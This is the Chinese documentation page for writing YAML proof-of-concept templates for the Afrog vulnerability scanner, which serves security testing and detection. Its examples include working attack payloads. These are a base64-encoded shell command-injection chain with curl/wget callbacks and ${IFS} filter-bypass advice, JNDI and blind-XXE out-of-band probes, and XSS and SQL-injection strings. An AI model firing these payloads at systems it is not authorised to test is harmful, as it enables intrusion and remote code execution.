<div style="display: flex; gap: 24px; align-items: flex-start;">

> 提示：这份 Wiki 页面将逐步迁移到主仓库的新文档树。建议优先阅读：
>
> - [PoC 快速开始](https://github.com/zan8in/afrog/blob/main/docs/zh/poc/quickstart.md)
> - [PoC 语法参考](https://github.com/zan8in/afrog/blob/main/docs/zh/poc/syntax.md)
> - [requires 指纹门控](https://github.com/zan8in/afrog/blob/main/docs/zh/poc/requires.md)
> - [brute 机制](https://github.com/zan8in/afrog/blob/main/docs/zh/poc/brute.md)
> - [OOB 带外检测](https://github.com/zan8in/afrog/blob/main/docs/zh/poc/oob.md)

<!-- 右侧内容 -->
<div style="flex: 1; min-width: 0;">

## 前言
Afrog 是一个基于 YAML 的漏洞检测框架，使用 POC（Proof of Concept）规则定义各类检测逻辑。本文档基于 Afrog 源码与官方 PoC 模板完整分析，覆盖从基础到高级的编写方法，所有示例均可直接复制使用，并严格遵循 Afrog 的语法与函数约束。

---

## 🔧 Afrog PoC 质量检查清单（建议 6 条，简单但够用）

*   命名一致 ：文件名 = poc\_id.yaml ，且 YAML 里 id 与文件名一致（否则覆盖不稳定）
*   定位明确 ：description/fofa（或识别点）能说明“适用目标是什么”
*   误报控制 ：expression 至少 2 个独立条件（例如 status + body 特征 / header 特征）
*   门控优先 ：高成本 PoC 必须加 requires （strict），并提供对应指纹 PoC 或复用已有指纹
*   请求克制 ：默认不要高频、多路径爆破；必要时写成最小验证链路
*   回归可跑 ：能在你的最小回归集里验证（哪怕是“不会误报”的验证）


## 🔧 基础语法

### POC 基础结构
每个 POC 文件由顶级键组成：
- 顶级键：`id`、`info`、`set`、`rules`、`expression`
- 位置与缩进必须符合 YAML 规范（空格缩进，推荐 2 空格）

简单示例（结构演示）：
```yaml
id: demo-basic

info:
  name: 基础结构示例
  author: your-name
  severity: info

set:
  token: "abc123"

rules:
  r0:
    request:
      method: GET
      path: /status
    expression: response.status == 200

expression: r0()
```

实际应用示例（含头部与体）：
```yaml
id: demo-basic-headers-body

info:
  name: 基础结构（头体）
  author: your-name
  severity: low

set:
  ua: "Afrog/3.0"

rules:
  r0:
    request:
      method: POST
      path: /api/login
      headers:
        User-Agent: "{{ua}}"
        Content-Type: application/json
      body: '{"username":"admin","password":"admin"}'
    expression: response.status == 200 && response.body.bcontains(b"token")

expression: r0()
```

复杂组合示例（多规则 + 顶层表达式）：
```yaml
id: demo-basic-multi

info:
  name: 多规则基础结构
  author: your-name
  severity: medium

rules:
  ping:
    request:
      method: GET
      path: /ping
    expression: response.status == 200 && response.body.bcontains(b"pong")

  version:
    request:
      method: GET
      path: /version
    expression: response.status == 200 && "[0-9]+\\.[0-9]+".bmatches(response.body)

expression: ping() && version()
```

### Info 信息定义
字段与语义必须严格遵循 Afrog：
- 必填：`name`, `author`, `severity`
- 可选：`description`, `tags`, `created`, `reference`, `verified`, `requires`, `requires-mode`
- 严重级别：`critical | high | medium | low | info`

`requires`/`requires-mode` 用于声明 PoC 的指纹依赖（常用于弱口令/爆破类 PoC 的“先指纹后执行”流程）。详细说明与排障请参考：[requires 指纹门控：用法教程与问题答疑](requires-gating-guide)

简单示例：
```yaml
info:
  name: 站点可达性检查
  author: your-name
  severity: info
```

实际应用示例（描述、参考、标签）：
```yaml
info:
  name: Apache Struts2 RCE 检测
  author: your-name
  severity: critical
  description: 检测目标是否存在 Struts2 远程代码执行漏洞
  reference:
    - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-5638
  tags: struts,rce,apache
  created: 2024/01/01
```

复杂组合示例（验证标记、受影响版本说明）：
```yaml
info:
  name: WebLogic 反序列化检测
  author: your-name
  severity: high
  verified: true
  description: 检测 WebLogic WLS Security 组件反序列化漏洞
  reference:
    - https://www.oracle.com/security-alerts/
  tags: weblogic,deserialization,rce
  created: 2024/04/10
```

### Set 变量定义
`set` 用于定义可在 POC 中引用的变量。多数内置函数可在 `set`、`expression` 中使用；在请求字段里写 `{{...}}` 时，也支持直接求值并渲染结果。

简单示例：
```yaml
set:
  username: admin
  password: admin
```

实际应用示例（动态随机与编码）：
```yaml
set:
  rboundary: randomLowercase(8)
  xss_payload: "<script>alert(1)</script>"
  xss_payload_encoded: urlencode(xss_payload)
```

复杂组合示例（组合多个工具函数）：
```yaml
set:
  randfile: randomLowercase(10)
  raw_token: "admin:password"
  token_b64: base64(raw_token)
  today: shortyear() + "-" + month() + "-" + day()
```

实战示例（多层 payload 组合后写入 Header）：
```yaml
set:
  payload: |
    "curl -s " + oob.DNS + " || wget -qo- " + oob.DNS
  base64payload: base64(payload)
  cookiepayload: |
    "echo${IFS}" + base64payload + "|base64${IFS}-d|sh"

rules:
  r0:
    request:
      method: GET
      path: /test
      headers:
        X: "{{payload}}"
        Cookie: "`{{cookiepayload}}`"
    expression: true
expression: r0()
```

这个写法适合“先在 `set` 里拼好字符串，再在请求头里复用”的场景，重点有 4 个：
- `payload`：先拼出基础命令，这里把 `{{oob.DNS}}` 当作回连地址嵌进去
- `base64payload`：再对上一步结果做 `base64(...)`，方便构造二次执行链
- `cookiepayload`：继续拼接成 shell 可执行片段，然后放进 `Cookie` 等头部里
- `headers`：最终通过 `{{payload}}`、`{{cookiepayload}}` 引用变量，避免把长 payload 直接写死在请求里

实战建议：
- 需要回连时，直接在 `set` 或请求体里使用 `oob.DNS` / `oob.HTTP`，不需要手动初始化 `oob`
- 命令中如果需要空格绕过，优先用 `${IFS}` 这类写法；注意要写成字符串拼接的一部分
- 多层 payload 建议拆成 `payload -> 编码后 payload -> 最终利用 payload` 三段，调试和复用都更清晰
- 如果要在 Header 里使用反引号、引号、管道符，优先先在 `set` 里完成拼接，再通过模板变量引用

### 内置便捷变量与 Helper
为了减少高频、机械、容易写错的样板代码，Afrog 现在已经提供了一些“可以直接在规则里使用”的内置变量和 Helper。  
它们的目标不是替代原生写法，而是让常见场景更短、更稳，同时保持老 PoC 100% 兼容。

如果你只想快速查语法，不想在大文档里来回找，可以直接看单独速查页：[内置便捷变量与 Helper 速查](内置便捷变量与 Helper 速查)

适合优先记住的几类能力：
- OOB 变量：`{{oob.DNS}}`、`{{oob.HTTP}}`
- 文件上传默认变量：`{{rboundary}}`、`{{rfilename}}`、`{{rbody}}`
- 自删除验证 Helper：`{{jspDelete(rbody)}}`、`{{phpDelete(rbody)}}`、`{{aspxDelete(rbody)}}`、`{{aspDelete(rbody)}}`

#### 1）OOB 内置变量：直接用，不需要初始化
当 PoC 需要 DNS / HTTP 回连验证时，可以直接在 `set`、`body`、`headers` 中使用：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /vuln
      headers:
        Content-Type: application/json
      body: |
        {"cmd":"curl -s {{oob.HTTP}} || nslookup {{oob.DNS}}"}
    expression: response.status == 200
```

使用建议：
- `{{oob.DNS}}`：适合 DNS 回连、XXE、JNDI、模板注入等场景
- `{{oob.HTTP}}`：适合需要 HTTP 访问回显链路的场景
- 不需要在 `set:` 中手动初始化 `oob`
- 需要做真正回连判定时，再配合 `oobCheck(protocol, timeout)` 使用

#### 2）文件上传默认变量：无需再在 `set` 里重复声明
文件上传 PoC 里，最常重复写的三类随机变量现在可以直接用：

- `{{rboundary}}`：默认 8 位随机小写字母，适合 multipart `boundary`
- `{{rfilename}}`：默认 6 位随机小写字母，适合作为上传文件名基础部分
- `{{rbody}}`：默认 10 位随机小写字母，适合作为验证标记串

原来常见写法：

```yaml
set:
  rboundary: randomLowercase(8)
  rfilename: randomLowercase(6)
  rbody: randomLowercase(10)
```

现在可以直接省略，直接在 `rules` 中使用：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /upload
      headers:
        Content-Type: multipart/form-data; boundary=----{{rboundary}}
      body: |
        ------{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{rfilename}}.jsp"
        Content-Type: image/jpeg

        hello-{{rbody}}
        ------{{rboundary}}--
    expression: response.status == 200
```

兼容规则：
- 如果你自己在 `set` 中显式声明了同名变量，仍然以 `set` 为准
- 如果你没有声明，引擎会自动注入默认值
- 同一个 `target × poc` 执行周期内，这些值保持一致，方便上传和验证两步共用

#### 3）自删除 Helper：把“回显 + 删除自身”封装成可复用函数
很多文件上传 PoC 里，真正重复的不是随机串本身，而是这类验证文件内容：

```jsp
<%out.println("marker");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
```

现在可以直接写成：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /upload
      headers:
        Content-Type: multipart/form-data; boundary=----{{rboundary}}
      body: |
        ------{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{rfilename}}.jsp"
        Content-Type: image/jpeg

        {{jspDelete(rbody)}}
        ------{{rboundary}}--
    expression: response.status == 200
```

目前支持：
- `jspDelete(rbody)`：输出 `rbody`，然后删除当前 JSP 文件
- `phpDelete(rbody)`：输出 `rbody`，然后删除当前 PHP 文件
- `aspxDelete(rbody)`：输出 `rbody`，然后删除当前 ASPX 文件
- `aspDelete(rbody)`：输出 `rbody`，然后删除当前 ASP 文件

设计原则：
- `rbody` 只负责“随机标记”
- `xxxDelete(...)` 只负责“生成对应语言的自删除验证文件内容”
- 仍然保留完全原生的 `body` 写法，不强制你使用这些 Helper

什么时候适合用：
- 文件上传漏洞验证
- 临时验证文件希望执行后自动清理
- 想减少 JSP / PHP / ASPX / ASP 自删除代码的重复粘贴

什么时候不建议用：
- 需要完全自定义文件内容
- 需要复杂逻辑、命令执行链或混淆绕过
- 目标场景的删除逻辑需要你自己手工控制

一句话记忆：
- 回连验证优先想到 `{{oob.DNS}}` / `{{oob.HTTP}}`
- 文件上传模板优先想到 `{{rboundary}}` / `{{rfilename}}` / `{{rbody}}`
- 自删除验证文件优先想到 `{{jspDelete(rbody)}}` 这一类 Helper

### Rules 规则与 Request
HTTP 请求字段：
- `method`：GET/POST/PUT/DELETE/HEAD/OPTIONS/PATCH
- `path`：请求路径（支持模板变量 `{{var}}`）
- `headers`：键值对
- `body`：字符串或多行文本（`|`）
- `follow_redirects`：是否跟随 3xx（可选）

简单示例（GET）：
```yaml
rules:
  r0:
    request:
      method: GET
      path: /health
    expression: response.status == 200
```

实际应用示例（POST JSON 与头部）：
```yaml
rules:
  login:
    request:
      method: POST
      path: /api/login
      headers:
        Content-Type: application/json
      body: '{"user":"{{username}}","pass":"{{password}}"}'
    expression: response.status == 200 && response.body.bcontains(b"token")
```

复杂组合示例（Raw HTTP 原始请求，详见后文 Raw 章节）：
```yaml
rules:
  raw_req:
    request:
      raw: |
        GET /api/users HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json
    expression: response.status == 200 && response.body.bcontains(b"users")
```

### Rules 的“三个小技巧”（小白教程）
这三个字段都写在某个 `rules.<ruleName>` 里，和 `request`、`expression` 同级，用来控制“什么时候继续跑下一条规则 / 什么时候停下来 / 什么时候先等一等”：
- `stop_if_match: true`：本条规则一旦匹配成功，立即停止执行后续规则
- `stop_if_mismatch: true`：本条规则一旦匹配失败，立即停止执行后续规则
- `before_sleep: 6`：执行本条规则前先 sleep N 秒（单位：秒，整数）

#### 1）stop_if_match：找到就收工（适合探测多个路径/多种特征）
场景：你要探测多个可能存在的路径，只要任意一个命中就算“确认存在”，那就让命中的那一条直接结束，节省请求。

写法示例（只要命中任意一个路径就结束）：
```yaml
id: demo-stop-if-match

info:
  name: stop_if_match 教程
  author: your-name
  severity: info

rules:
  r0:
    request:
      method: GET
      path: /swagger-ui/index.html
    expression: response.status == 200 && response.body.bcontains(b"Swagger UI")
    stop_if_match: true

  r1:
    request:
      method: GET
      path: /swagger/index.html
    expression: response.status == 200 && response.body.bcontains(b"Swagger UI")
    stop_if_match: true

expression: r0() || r1()
```

#### 2）stop_if_mismatch：前置没满足就别浪费（适合多步骤利用链/验证链）
场景：后面的请求依赖前面的结果，比如：先拿 token → 再带 token 请求敏感接口。前置失败就没必要继续跑。

写法示例（第一步失败就直接停）：
```yaml
id: demo-stop-if-mismatch

info:
  name: stop_if_mismatch 教程
  author: your-name
  severity: info

rules:
  login:
    request:
      method: POST
      path: /api/login
      headers:
        Content-Type: application/json
      body: '{"user":"admin","pass":"admin"}'
    expression: response.status == 200 && response.body.bcontains(b"token")
    stop_if_mismatch: true
    output:
      token: '"token":"(?P<token>[^"]+)".bsubmatch(response.body)'

  profile:
    request:
      method: GET
      path: /api/profile
      headers:
        Authorization: "Bearer {{token['token']}}"
    expression: response.status == 200 && response.body.bcontains(b"username")

expression: login() && profile()
```

#### 3）before_sleep：请求前先等等（适合异步生效/限频/写入落盘）
场景：有些系统“写入/触发”之后不会立刻生效，比如：导出任务、异步生成文件、缓存刷新；或者你想主动放慢节奏避免被限频。

写法示例（每次发请求前都等 6 秒）：
```yaml
id: demo-before-sleep

info:
  name: before_sleep 教程
  author: your-name
  severity: info

rules:
  r0:
    before_sleep: 6
    request:
      method: GET
      path: /api/slow-endpoint
    expression: response.status == 200

expression: r0()
```

#### 一个很实用的“默认行为”
当你的顶层 `expression` 只有一种连接关系时，Afrog 会自动做“早停”：
- 如果顶层表达式只有 `||`（例如 `r0() || r1() || r2()`），默认等价于“任意一个匹配就停”（类似 `stop_if_match`）
- 如果顶层表达式只有 `&&`（例如 `r0() && r1() && r2()`），默认等价于“任意一个不匹配就停”（类似 `stop_if_mismatch`）

### Expression 表达式
Afrog 使用 CEL（Common Expression Language）表达式。
常用对象与函数：
- `response.status`, `response.body`, `response_text`, `response.headers`, `response.content_type`, `response.raw_header`, `response.latency`
- 文本匹配：`contains`/`icontains`/`matches`/`rmatches`/`submatch`/`submatchall`
- 字节匹配：`bcontains`/`ibcontains`/`bmatches`/`bsubmatch`/`bsubmatchall`/`bcount` 等
- 计数匹配：`bcount`（bytes）/ `rcount`（string）

#### response.body vs response_text：怎么选？

- 默认优先用 `response.body`：不做解码、字节语义更稳定，也更快
- 只有在你需要“可读文本”（尤其中文/非 UTF-8）或你要使用 `submatch/rmatches/contains` 这类文本函数时，才使用 `response_text`

最常见迁移（解决“中文乱码/编码不一致导致提取失败”）：

1）从响应体里做正则提取（提取变量）

旧写法（对 bytes 做正则）：
```yaml
"<title>(?P<t>.+)</title>".bsubmatch(response.body)
```

新写法（对文本做正则）：
```yaml
"<title>(?P<t>.+)</title>".submatch(response_text)
```

2）从响应体里做正则判断（返回 True/False）

旧写法（对 bytes 做正则）：
```yaml
response.body.bcontains(b'协同办公')
```

新写法（对文本做正则）：
```yaml
response_text.contains("协同办公")
```

#### 计数匹配：bcount / rcount

当你需要“某个特征出现了几次”（例如：重复的 `<title>`、多段脚本、多个错误堆栈片段），用 `bcount/rcount` 直接统计命中次数，比 `matches/bmatches` 更直观。

- `bcount`：在 bytes 上计数（常用于 `response.body` / `response.raw_header`）
- `rcount`：在 string 上计数（常用于 `response_text` 或你自己拼出来的字符串）

示例 1：统计 `response.body` 里有多少个 `<title>...</title>`：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: |
      response.status == 200 &&
      "(?is)<title[^>]*>.*?</title>".bcount(response.body) >= 1
expression: r0()
```

示例 2：遇到中文/非 UTF-8 页面，优先用 `response_text` 再统计：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: |
      response.status == 200 &&
      "(?is)<title[^>]*>.*?</title>".rcount(response_text) >= 1
expression: r0()
```

#### trim：清理首尾空白

`trim(s)` 用于去除字符串首尾空白（空格/换行/制表符等），常见场景是：对 `headers` 字段、`submatch` 提取结果做一次清洗，避免因为前后空白导致误判或拼接错误。

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: |
      response.status == 200 &&
      trim(response.headers["content-type"]).icontains("text/html")
expression: r0()
```

简单示例：
```yaml
expression: response.status == 200
```

实际应用示例（大小写不敏感包含与延迟判断）：
```yaml
expression: response.status == 200 && response.body.ibcontains(b"success") && response.latency < 3000
```

复杂组合示例（正则与多条件）：
```yaml
expression: |
  response.status == 200 &&
  "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".rmatches(response_text) &&
  !response_text.icontains("error")
```

### Extractors 数据提取器
用于从响应中提取变量，供后续规则使用。

Output 方式：（推荐）

简单示例（正则提取单值）：
```yaml
rules:
  r0:
    request:
      method: GET
      path: /profile
    expression: response.status == 200
    output:
      web_title: '"<title>(?P<webtitle>.+)</title>".submatch(response_text)'
  r1:
    request:
      method: GET
      path: /title={{web_title['webtitle']}}
    expression: response.status == 200
expression: r0() && r1()
```

文本提取写法（中文/非 UTF-8 更稳，提取结果可读）：
```yaml
rules:
  r0:
    request:
      method: GET
      path: /profile
    expression: response.status == 200
    output:
      web_title: '"<title>(?P<webtitle>.+)</title>".submatch(response_text)'
  r1:
    request:
      method: GET
      path: /title={{web_title['webtitle']}}
    expression: response.status == 200
expression: r0() && r1()
```

实际应用示例（多值提取与引用）：
```yaml
rules:
  get_config:
    request:
      method: GET
      path: /api/config
    expression: response.status == 200
    output:
      web_title: '"<title>(?P<webtitle>.+)</title>".submatch(response_text)'
      web_cookie: '"Set-Cookie: (?P<webcookie>.+)".bsubmatch(response.raw_header)'

  use_key:
    request:
      method: GET
      path: /api/admin?title={{web_title['webtitle']}}
      headers:
        Cookie: "{{web_cookie['webcookie']}}"
    expression: response.status == 200 && response_text.icontains("admin")
```

动态多值提取并遍历验证（推荐搭配 `brute`）：
```yaml
rules:
  r0:
    request:
      method: GET
      path: /api/templates
    expression: response.status == 200
    output:
      id_matches: '"\"id\":\"(?P<tid>[0-9]+)\"".bsubmatchall(response.body)'

  r1:
    brute:
      mode: clusterbomb
      commit: winner
      continue: false
      template_id: id_matches["tid"]
    request:
      method: GET
      path: /api/check?id={{template_id}}
    expression: response.status == 200 && response_text.icontains("success")
expression: r0() && r1()
```

说明：
- `bsubmatchall/submatchall` 会返回 `map[string][]string`
- `id_matches["tid"]` 的结果是一个字符串列表
- `brute` 现在既支持 YAML 里直接写死的列表，也支持引用上一步动态提取出来的列表
- 如果只想拿第一个值，用 `submatch/bsubmatch`；如果要遍历全部值，用 `submatchall/bsubmatchall + brute`

Extractors 方式：

简单示例（正则提取单值）：
```yaml
rules:
  r0:
    request:
      method: GET
      path: /profile
    expression: response.status == 200
    extractors:
      - type: regex
        extractor:
          web_title: '"<title>(?P<webtitle>.+)</title>".bsubmatch(response.body)'
  r1:
    request:
      method: GET
      path: /title={{web_title['webtitle']}}
    expression: response.status == 200
expression: r0() && r1()
```

实际应用示例（多值提取与引用）：
```yaml
rules:
  get_config:
    request:
      method: GET
      path: /api/config
    expression: response.status == 200
    extractors:
      - type: regex
        extractor:
          web_title: '"<title>(?P<webtitle>.+)</title>".bsubmatch(response.body)'
          web_cookie: '"Set-Cookie: (?P<webcookie>.+)".bsubmatch(response.raw_header)'

  use_key:
    request:
      method: GET
      path: /api/admin?title={{web_title['webtitle']}}
      headers:
        Cookie: "{{web_cookie['webcookie']}}"
    expression: response.status == 200 && response.body.icontains("admin")
```

---

## ⚡ 中级技巧

### 条件判断与组合
- 逻辑：`&&`, `||`, `!`
- 比较：`==`, `!=`, `>`, `<`, `>=`, `<=`

简单示例：
```yaml
expression: response.status == 200 || response.status == 302
```

实际应用示例（组合判断）：
```yaml
expression: response.status == 200 && response.body.bcontains(b"dashboard")
```

复杂组合示例（嵌套与正则）：
```yaml
expression: (response.status == 200 && response.body.bcontains(b"SUCCESS")) || (response.status >= 500 && response.body.ibcontains(b"exception"))
```

### 变量作用域与引用
- `set` 定义的变量在整个 POC 中可引用：`{{var}}`
- 从 `extractors`、`output` 提取的变量同样可在后续规则中引用

### 内置函数与使用限制
依据源码与官方约定：
- 常用函数：`randomLowercase`, `randomInt`, `base64`, `base64Decode`, `urlencode`, `urldecode`, `md5`, `hexdecode`, `toUpper`, `toLower`, `substr`, `replaceAll`, `printable`, `faviconHash`, `versionCompare`, `ysoserial`, `aesCBC`, `repeat`, `decimal`, `length`, `trim`, `bcount`, `rcount`, `timestamp_second`, `year`, `shortyear`, `month`, `day`, `oobCheck`, `oobEvidence`, `wait`, `jndi`, `sleep`

#### 日期与时间（无参调用）
- `year()`：返回 4 位年份（例如 `2026`）
- `shortyear()`：返回 2 位年份（例如 `26`）
- `month()`：返回 2 位月份（`01`-`12`）
- `day()`：返回 2 位日期（`01`-`31`）
- `timestamp_second()`：返回 Unix 秒级时间戳（string）

示例（常用拼接）：
```yaml
set:
  today: shortyear() + "-" + month() + "-" + day()
  logfile: shortyear() + "_" + month() + "_" + day() + ".log"
  now_s: timestamp_second()
```

示例：
```yaml
set:
  q_raw: "<script>alert(1)</script>"
  q: urlencode(q_raw)

rules:
  r0:
    request:
      method: GET
      path: /search?q={{q}}
    expression: response.status == 200 && response.body.bcontains(b"search")
```

### 请求与响应变量
- 请求变量（只读）：`request.url`, `request.url.host`, `request.url.path`, `request.url.query`
- 响应变量：
  - `response.body`：响应体 bytes（适合 `bcontains/bmatches/bsubmatch` 等字节函数）
  - `response_text`：响应体文本 string（按响应的 `charset` 等信息尝试解码，适合中文与正文文本，推荐用于 `icontains/rmatches/submatch`）
  - `response.status`, `response.headers`, `response.content_type`, `response.raw_header`, `response.latency`, `response.raw`（字节流）

#### URL 相关（request.url / response.url）

`request.url` / `response.url` 的类型都是 `UrlType`（一个结构体对象）。常见字段可以直接点出来用：

以 `http://example.com:8080/a?c=d#x=y` 为例：

- `request.url.scheme`：`http`
- `request.url.domain`：`example.com`
- `request.url.host`：`example.com:8080`
- `request.url.port`：`8080`
- `request.url.path`：`/a`
- `request.url.query`：`c=d`
- `request.url.fragment`：`x=y`

最常见的“拼接用法”：

```yaml
set:
  baseurl: request.url
rules:
  r0:
    request:
      method: GET
      path: /a?c=d
      headers:
        Referer: "{{baseurl}}/admin/login.php"
    expression: |
      response.status == 200 &&
      request.url.domain == "example.com"
    
```


### Brute 字典枚举（规则级）
`brute` 用于在**单条规则**内对一个或多个变量做枚举，从而自动发起多次请求并复用同一套 `expression` 校验逻辑。典型用途是：
- 常见路径探测（phpinfo、备份文件、管理后台等）
- 简单口令尝试（弱口令 / 默认口令）
- 参数枚举（id、page、action 等）
- 从上一步响应里提取多个候选值，再逐个继续验证

基础写法（单变量枚举）：
```yaml
rules:
  r0:
    brute:
      mode: clusterbomb
      commit: winner
      continue: false
      p:
        - /phpinfo.php
        - /info.php
        - /test.php
    request:
      method: GET
      path: "{{p}}"
    expression: response.status == 200 && response.body.bcontains(b"PHP Version")
expression: r0()
```

最小写法的默认值：
如果你只写 payload 变量，没有显式写 `mode`、`commit`、`continue`，默认等价于：

```yaml
brute:
  mode: clusterbomb
  commit: winner
  continue: false
  p:
    - /
    - /jeecg-boot
```

这表示：
- 默认按 `clusterbomb` 方式遍历
- 命中后保留第一组命中的变量、请求和响应
- 默认命中即停，不再继续尝试后续 payload
- 如果只有一个变量，例如 `p`，实际效果就是按列表顺序一个个执行

多变量枚举：
- `mode: clusterbomb`：按变量顺序做笛卡尔积组合（请求量=各列表长度相乘）
- `mode: pitchfork`：按索引对齐组合（请求量=min(各列表长度)）
```yaml
rules:
  r0:
    brute:
      mode: pitchfork
      commit: last
      continue: true
      username:
        - admin
        - root
      password:
        - admin
        - 123456
    request:
      method: POST
      path: /login
      body: "u={{username}}&p={{password}}"
    expression: response.status == 302
expression: r0()
```

动态列表示例（配合 `output`）：
```yaml
rules:
  r0:
    request:
      method: GET
      path: /api/templates
    expression: response.status == 200
    output:
      id_matches: '"\"id\":\"(?P<tid>[0-9]+)\"".bsubmatchall(response.body)'

  r1:
    brute:
      mode: clusterbomb
      commit: winner
      continue: false
      template_id: id_matches["tid"]
    request:
      method: GET
      path: /api/check?id={{template_id}}
    expression: response.status == 200 && response_text.icontains("success")
expression: r0() && r1()
```

`commit` / `continue` 语义（决定命中后“保留哪一次尝试”的变量与 request/response）：
- `commit: winner` / `first`：保留**首次命中**的那次变量与 request/response（默认）
- `commit: last`：保留**最后一次命中**的那次变量与 request/response（通常配合 `continue: true`）
- `commit: none`：不保留 brute payload 变量，但仍保留命中的 request/response（避免污染后续规则）
- `continue: false`：一旦命中就停止枚举；`continue: true`：命中后继续枚举

组合理解：
- `commit: winner/first` + `continue: false`：命中即停，保留当前这次命中结果
- `commit: winner/first` + `continue: true`：继续枚举，但最终保留第一次命中结果
- `commit: last` + `continue: true`：继续枚举，最终保留最后一次命中结果
- `commit: none`：不会把 brute 变量提交到全局变量里，但命中的 request/response 仍可用于后续判断

补充说明：
- `brute` 既支持 YAML 里直接写死的静态列表，也支持引用运行期表达式求值出来的字符串列表
- `winner` 和 `first` 目前是同义配置

运行时保护：
- `--brute-max-requests`：限制每条规则 brute 的最大请求数（默认 5000，设置为 0 表示不限制）
- 规则对应的截断标记：`__brute_truncated_<rule>`（bool），例如 `__brute_truncated_r0`

---

## 🚀 高级应用

### 多步骤规则组合
注意：
- 每个规则的 `expression` 必须独立判断，不能依赖前一个规则的结果。
- 最后一个规则的 `expression` 通常用于判断最终结果。
- `POST` 请求中，如果不指定 `Content-Type `的话，默认自动添加 `Content-Type: application/x-www-form-urlencoded` 头部。


简单示例（两步组合）：
```yaml
id: steps-demo
info:
  name: 两步组合
  author: your-name
  severity: medium

rules:
  step1:
    request:
      method: GET
      path: /login
    expression: response.status == 200 && response.body.icontains("csrf_token")

  step2:
    request:
      method: POST
      path: /login
      body: "username=admin&password=admin"
    expression: response.status == 302

expression: step1() && step2()
```

### OOB 盲注与外带检测
Afrog 支持 OOB（Out-of-Band）交互检测，常用于 DNS/HTTP 外带验证。

建议：
- 在请求中使用 `{{oob.DNS}}` / `{{oob.HTTP}}` 触发回连；无需在 `set:` 里初始化 `oob`
- 在 `expression` 中使用 `oobCheck(protocol, timeout)` 等待命中，并尽量与“触发成功”的条件组合，例如 `response.status == 200 && oobCheck("http", 3)`
- 超时建议：HTTP 通常用 `3`；DNS 通常用 `5`；若回连可能异步触发，可逐步提高到 `8~15`

实际应用示例（DNS OOB）：
```yaml
id: blind-xxe-oob
info:
  name: 盲 XXE OOB 检测
  author: your-name
  severity: high

rules:
  r0:
    request:
      method: POST
      path: /xml-endpoint
      headers:
        Content-Type: application/xml
      body: |
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE root [
          <!ENTITY % remote SYSTEM "http://{{oob.DNS}}">
          %remote;
        ]>
        <root>test</root>
    expression: oobCheck(oob.ProtocolDNS, 5)

expression: r0()
```

复杂组合示例（JNDI 注入头）：
```yaml
id: jndi-header-oob
info:
  name: JNDI 注入 OOB 检测
  author: your-name
  severity: critical

rules:
  r0:
    request:
      method: GET
      path: /
      headers:
        X-Forwarded-For: "${jndi:ldap://{{oob.DNS}}}"
    expression: oobCheck(oob.ProtocolDNS, 5)

expression: r0()
```

### 原始请求 Raw HTTP
适用于复杂 HTTP 报文（如多段、升级、特别头部顺序等）。
```yaml
rules:
  raw_req:
    request:
      type: http
      raw: |
        GET /ws HTTP/1.1
        Host: {{Hostname}}
        Upgrade: websocket
        Connection: Upgrade
        Sec-WebSocket-Version: 13
    expression: response.status == 101 && response.raw_header.ibcontains(b"upgrade")
```

### TCP 协议检测
用于识别网络服务特征（如数据库）。
```yaml
id: tcp-detect
info:
  name: TCP 服务识别
  author: your-name
  severity: info

rules:
  mysql:
    request:
      type: tcp
      host: "{{Hostname}}"
      port: 3306
      data: "\n"
    expression: response.raw.ibcontains(b"mysql") || response.raw.ibcontains(b"mariadb")

expression: mysql()
```

#### TCP/SSL 多步会话 Steps（读写链路与变量保存）
`tcp/ssl` 请求新增 `request.steps`，用于在同一条连接内按顺序执行多次 `read` / `write`，适合 POP3/IMAP/SMTP/Redis 等需要“先读 banner 再发命令再读结果”的协议探测与利用场景。

- `read` 支持 `read-until`（按分隔符截断读取）与 `save-as`（保存为变量供表达式引用）
- `read-type` 可选 `bytes/string`（否则默认保存为 `proto.Response`），便于在表达式中直接使用 bytes/string 相关函数

pop3-detect.yaml 

``` yaml
request:
  type: tcp
  host: "{{host}}"
  steps:
    - read:
        read-size: 4096
        read-timeout: 3
        read-until: "\r\n"
        read-type: bytes
        save-as: banner
    - write:
        data: "CAPA\r\n"
    - read:
        read-size: 8192
        read-timeout: 3
        read-until: "\r\n.\r\n"
        read-type: bytes
        save-as: capa
expression: banner.bcontains(b"+OK") && capa.bcontains(b"+OK")
```

详细用法与完整示例请参考：[TCP/SSL 多步会话 Steps（读写链路与变量保存）](https://github.com/zan8in/afrog/blob/main/docs/TCP/SSL%20多步会话%20Steps（读写链路与变量保存）.md)

---

## 💡 实战案例

### XSS（反射型与存储型）
简单示例（反射型）：
```yaml
id: xss-reflect
info:
  name: 反射型 XSS 检测
  author: your-name
  severity: medium

set:
  payload_raw: "<script>alert(1)</script>"
  payload: urlencode(payload_raw)

rules:
  r0:
    request:
      method: GET
      path: /search?q={{payload}}
    expression: response.status == 200 && response.body.bcontains(bytes(payload_raw))

expression: r0()
```

实际应用示例（存储型）：
```yaml
id: xss-stored
info:
  name: 存储型 XSS 检测
  author: your-name
  severity: medium

set:
  c_raw: "<img src=x onerror=alert(1)>"
  c: urlencode(c_raw)

rules:
  submit:
    request:
      method: POST
      path: /comment
      body: "name=test&comment={{c}}"
    expression: response.status == 200

  verify:
    request:
      method: GET
      path: /comments
    expression: response.status == 200 && response.body.bcontains(bytes(c_raw))

expression: submit() && verify()
```

### SQL 注入与时间盲注
简单示例（数字型）：
```yaml
id: sqli-num
info:
  name: 数字型 SQL 注入
  author: your-name
  severity: high

set:
  rid: randomInt(10000, 99999)

rules:
  r0:
    request:
      method: GET
      path: /product?id={{rid}} AND 1=1
    expression: response.status == 200 && response.body.ibcontains(b"product")

expression: r0()
```

实际应用示例（字符型）：
```yaml
id: sqli-str
info:
  name: 字符型 SQL 注入
  author: your-name
  severity: high

rules:
  r0:
    request:
      method: GET
      path: /search?q=test' AND '1'='1
    expression: response.status == 200 && response.body.ibcontains(b"search results")

expression: r0()
```

